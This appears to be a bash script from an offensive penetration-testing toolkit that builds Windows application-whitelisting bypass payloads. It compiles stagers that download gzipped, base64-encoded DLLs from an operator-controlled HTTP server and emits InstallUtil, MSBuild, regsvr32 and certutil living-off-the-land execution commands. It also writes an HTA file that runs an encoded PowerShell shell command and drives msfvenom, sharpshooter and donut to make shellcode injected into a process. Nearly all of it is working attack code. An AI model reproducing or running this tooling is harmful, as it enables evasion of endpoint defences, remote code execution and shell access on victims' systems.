#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

compile_bypass() {
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Bypass"
    fi
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        get_powershell_interactive_shell_memory
    fi
    echo "cmd=$cmd"
    cmd=$(escape_sed "$cmd")
    if [[ -d $target_src_dir ]]; then
        rm -rf "$target_src_dir/"
    fi
    cp -rf $SCRIPTDIR/../cs/Bypass $target_src_dir
    sed -i -E 's/\{cmd\}/'"$cmd"'/g' $target_src_dir/Program.cs
    if [[ ! -f $target_src_dir/$target_src_dir.csproj ]]; then
        mv $target_src_dir/Bypass.csproj $target_src_dir/$target_src_dir.csproj
    fi
    if [[ -z $bypass_target_output_format ]]; then
        bypass_target_output_format="Exe"
    fi
    sed -i -E 's/Exe/'"$bypass_target_output_format"'/g' $target_src_dir/$target_src_dir.csproj
    if [[ ! -f $target_src_dir/Program.cs ]]; then
        echo "Source file does not exist: $target_src_dir/Program.cs"
        return 1
    fi
    build_dotnet "$target_src_dir"
    unzip -o "$target_zip_file"
    output_cmd=$(generate_windows_download "$target_build_dir/Bypass.exe" "$temp_dir\\Bypass.exe")  
    echo "$output_cmd"
}

compile_bypass_stager() {
    set_windows_temp_dir
    if [[ -z $target_dll ]]; then
        target_dll="$target_build_dir/$output_file"
        echo "target_dll is not set, using default: $target_dll"
    fi
    if [[ ! -f $target_dll ]]; then
        echo "Target DLL does not exist: $target_dll"
        return 1
    fi
    if [[ -z $bypass_stager_target_src_dir ]]; then
        bypass_stager_target_src_dir="BypassStager_$(basename "$target_dll" .dll)"
        echo "bypass_stager_target_src_dir is not set, using default: $bypass_stager_target_src_dir"
    fi
    if [[ $target_dll == *".dll" ]] || [[ $target_dll == *".exe" ]]; then
        echo "Target DLL is valid: $target_dll"
    else
        echo "Target DLL is not valid: $target_dll"
        return 1
    fi
    local encoded_target_dll=${target_dll%.dll}.txt
    gzip -c "$target_dll" | base64 -w0 > "$encoded_target_dll"

    if [[ -d $bypass_stager_target_src_dir ]]; then
        rm -rf "$bypass_stager_target_src_dir"
    fi
    cp -rf $SCRIPTDIR/../cs/BypassStager $bypass_stager_target_src_dir
    if [[ ! -f $bypass_stager_target_src_dir/$bypass_stager_target_src_dir.csproj ]]; then
        mv $bypass_stager_target_src_dir/BypassStager.csproj $bypass_stager_target_src_dir/$bypass_stager_target_src_dir.csproj
    fi
    if [[ -z $bypass_target_output_format ]]; then
        bypass_target_output_format="Exe"
    fi
    sed -i -E 's/Exe/'"$bypass_target_output_format"'/g' $bypass_stager_target_src_dir/$bypass_stager_target_src_dir.csproj
    if [[ ! -f $bypass_stager_target_src_dir/Program.cs ]]; then
        echo "Source file does not exist: $bypass_stager_target_src_dir/Program.cs"
        return 1
    fi
    local downloadUrl="http://$http_ip:$http_port/$encoded_target_dll"
    downloadUrl=$(escape_sed "$downloadUrl")
    sed -i -E 's/\{downloadUrl\}/'"$downloadUrl"'/g' $bypass_stager_target_src_dir/Program.cs
    if [[ -z "$payload_class" ]]; then
        payload_class="Program"
    fi
    sed -i -E 's/\{payload_class\}/'"$payload_class"'/g' $bypass_stager_target_src_dir/Program.cs
    if [[ -z "$payload_method" ]]; then
        payload_method="Main"
    fi
    sed -i -E 's/\{payload_method\}/'"$payload_method"'/g' $bypass_stager_target_src_dir/Program.cs
    if [[ -z "$payload_arguments" ]]; then
        payload_arguments=""
    fi
    sed -i -E 's/\{payload_arguments\}/'"$payload_arguments"'/g' $bypass_stager_target_src_dir/Program.cs

    build_dotnet "$bypass_stager_target_src_dir"
    unzip -o "$target_zip_file"
    output_cmd=$(generate_windows_download "$target_build_dir/$bypass_stager_target_src_dir.exe" "$temp_dir\\$bypass_stager_target_src_dir.exe")  
    echo "$output_cmd"
}

encode_certutil() {
    local input_file=$1
    if [[ -z $input_file ]]; then
        echo "Input file is not specified"
        return 1
    fi
    if [[ ! -f $input_file ]]; then
        echo "Input file does not exist: $input_file"
        return 1
    fi
    local encoded_file=$(base64 -w0 "$input_file")
    local encoded_filename=""$input_file".b64"
    echo "$encoded_file" > "$encoded_filename"

    output_cmd=$(generate_windows_download "$encoded_filename" "$temp_dir\\$(basename "$encoded_filename")")
    output_cmd+="certutil -decode $temp_dir\\$(basename "$encoded_filename") $temp_dir\\$(basename "$input_file");"
    echo "$output_cmd"
}

get_installutil_command() {
    local input_file=$1
    local target_architecture_framework=Framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    local installutil_additional_commands_local=""
    if [[ ! -z $installutil_additional_commands ]]; then
        installutil_additional_commands_local="$installutil_additional_commands"
    fi
    if [[ ! -z $installutil_additional_commands_local ]]; then
        local installutil_background=false
    fi
    local installutil_background_local=""
    if [[ -z $installutil_background ]] || [[ $installutil_background == "true" ]]; then
        if [[ -z $prompt_type ]] || [[ $prompt_type == "powershell" ]]; then
            output_cmd="Start-Process -FilePath C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\InstallUtil.exe -ArgumentList '/logfile= /LogToConsole=false $installutil_additional_commands_local /U $input_file'"
        else
            output_cmd="Start /b C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false $installutil_additional_commands_local /U $input_file"
        fi
    else
        output_cmd="C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false $installutil_additional_commands_local /U $input_file"
    fi
    echo "$output_cmd"
}

get_installutil_bypass_stager() {

    compile_bypass_stager
    local command="$output_cmd"
    get_installutil_command "$temp_dir\\$bypass_stager_target_src_dir.exe"
    command+="$output_cmd"
    output_cmd="$command"
    echo "$output_cmd"
}

get_installutil_bypass() {
    set_windows_temp_dir
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        get_powershell_interactive_shell_memory
        echo "$cmd" > bypass_cmd.txt
        cmd=$(generate_iwr_cradle "bypass_cmd.txt")
    fi
    local command=""
    compile_bypass
    encode_certutil "build/$target_src_dir.exe"
    command+="$output_cmd"
    get_installutil_command "$temp_dir\\$target_src_dir.exe"
    command+="$output_cmd"
    output_cmd="$command"
    echo "$output_cmd"
}

get_msbuild_bypass_dll() {
    if [[ ! -z $dll_name ]] && [[ -f $dll_name ]]; then
        echo "Using existing $dll_name" 
    else        
        build_conty_dll
    fi
    if [[ ! -f $dll_name ]]; then
        echo "DLL not found: $dll_name"
        return 1
    fi
    if [[ -z $target_architecture ]]; then
        target_architecture="x86"
    fi    
    echo "target_architecture=$target_architecture"
    base64_payload=$(base64 -w0 "$dll_name")
    base64_payload=$(escape_sed "$base64_payload")
    bypass_file="bypass_dll_${host_ip}_${host_port}.xml"
    cp $SCRIPTDIR/../xml/bypass_dll.xml "$bypass_file"
    sed -i -E 's/\{base64_payload\}/'"$base64_payload"'/g' "$bypass_file"
    sed -i -E 's/\{class_name\}/MainClass/g' "$bypass_file"
    sed -i -E 's/\{method_name\}/Main/g' "$bypass_file"
    windows_download_type="bitsadmin"
    set_windows_temp_dir
    generate_windows_download "$bypass_file" "$bypass_file"
    local target_architecture_framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    echo "C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\MSBuild.exe $temp_dir\\$bypass_file"
       
}

get_msbuild_bypass_powershell() {
    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        set_powershell_interactive_shell_memory
        echo "cmd=$cmd"
    fi
    base64_payload=$(echo "$cmd" | base64 -w0)
    bypass_file="bypass_powershell_${host_ip}_${host_port}.xml"
    cp $SCRIPTDIR/../xml/bypass_powershell.xml "$bypass_file"
    sed -i -E 's/\{base64_payload\}/'"$base64_payload"'/g' "$bypass_file"
    windows_download_type="bitsadmin"
    generate_windows_download "$bypass_file" 
    local target_architecture_framework
    if [[ $target_architecture == "x86" ]]; then
        target_architecture_framework="Framework"
    else
        target_architecture_framework="Framework64"
    fi
    echo "C:\\Windows\\Microsoft.NET\\$target_architecture_framework\\v4.0.30319\\MSBuild.exe $temp_dir\\$bypass_file"

}

get_regsvr32_bypass() {

    encode_certutil "$dll_name"
    echo "regsvr32 /s /n /u /i:$temp_dir\\$(basename "$dll_name") scrobj.dll"
}

get_simple_hta_bypass() {

    if [[ -z $cmd ]]; then
        echo "cmd is not set. Using default"
        local target_architecture=x86
        set_powershell_interactive_shell_memory
        cmd=$(encode_powershell "$cmd")
        echo "cmd=$cmd"
    fi

cat <<EOF > "bypass.hta"
<html>
<head>
<script language="JScript">
var shell = new ActiveXObject("WScript.Shell");
shell.Run("$cmd");
</script>
</head>
</html>
EOF

    attachment="bypass.hta"
    echo "Generated HTA file: $attachment"

}

get_sharpshooter_hta() {
    local sharpshooter_payload_type=hta
    local target_architecture="Any CPU"
    run_sharpshooter
    attachment=$sharpshooter_output.hta
    echo "Generated HTA file: $attachment"
}


create_dotnettojscript_hta() {
    local target_architecture="Any CPU"
    create_DotNetToJScript
    hta_filename="demo.hta"
    echo "<html><head><script language=\"JScript\">" > "$target_build_dir/$hta_filename"
    cat "$target_build_dir/demo.js" >> "$target_build_dir/$hta_filename"
    echo "</script></head></html>" >> "$target_build_dir/$hta_filename"
    attachment="$target_build_dir/$hta_filename"
    echo "Generated HTA file: $attachment"
}

generate_hta() {
    get_simple_hta_bypass
}

run_sharpshooter() {

    if [[ -z $sharpshooter_payload_type ]]; then
        sharpshooter_payload_type="js"
    fi
    if [[ -z $sharpshooter_dotnetver ]]; then
        sharpshooter_dotnetver="4"
    fi
    local stageless_option=""
    if [[ -z $sharpshooter_stageless ]] || [[ $sharpshooter_stageless != "true" ]]; then
        sharpshooter_stageless="--stageless"
    fi
    if [[ -z $sharpshooter_output ]]; then
        sharpshooter_output="sharpshooter_output"
    fi
    if [[ -z $payload_output ]]; then
        echo "Running to generate the payload using msfvenom"
        local payload_format=raw
        generate_msfvenom_payload
    fi
    local command="sharpshooter --payload \"$sharpshooter_payload_type\" --dotnetver \"$sharpshooter_dotnetver\" $sharpshooter_stageless --rawscfile \"$payload_output\" --output \"$sharpshooter_output\""
    echo "Executing command: $command"
    eval $command
}

create_donut_bypass() {

    if [[ -z $target_binary ]]; then
        echo "target_binary is not set."
        return 1
    fi
    if [[ -z $target_binary_arguments ]]; then
        echo "target_binary_arguments is not set. Ensure this is your intention"
    fi
    if [[ -z $process_name ]]; then
        process_name="notepad"
        echo "process_name is not set. Defaulting to notepad."
    fi    
    local payload_file="$target_binary.bin"
    local target_architecture_flag="-a 2"
    if [[ ! -z $target_architecture ]]; then
        if [[ $target_architecture == "x64" ]]; then
            target_architecture_flag="-a 2"
        elif [[ $target_architecture == "x86" ]]; then
            target_architecture_flag="-a 1"
        fi
    fi
    local target_binary_arguments_option
    if [[ -z $target_binary_arguments ]]; then
        target_binary_arguments_option=""
    else
        target_binary_arguments_option="-p \"$target_binary_arguments\""
    fi
    local donut_command="donut -f 1 -o \"$payload_file\" $target_architecture_flag $target_binary_arguments_option -i \"$target_binary\""
    echo "Executing donut command: $donut_command"
    eval $donut_command    
    gzip -c "$payload_file" | base64 -w0 > "$payload_file.txt"
    payload_file="$payload_file.txt"
    echo "Payload file: $payload_file"
    local target_binary_local=$(basename "$target_binary")
    local target_psfile="run_donut_bypass_${target_binary_local}_${process_name}.ps1"
    cp $SCRIPTDIR/../ps1/run_donut_bypass.ps1 $target_psfile
    sed -i "s/{process_name}/$process_name/g" $target_psfile
    sed -i "s/{http_ip}/$http_ip/g" $target_psfile
    sed -i "s/{http_port}/$http_port/g" $target_psfile
    local payload_file_local=$(escape_sed "$payload_file")
    sed -i "s/{payload_file}/$payload_file_local/g" $target_psfile
    output_cmd=$(generate_iwr_cradle "$target_psfile")
    echo "$output_cmd"
}

get_applocker_status() {
    echo "Get-Service -Name AppIDSvc"
    echo '(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object RuleCollectionType, EnforcementMode'
}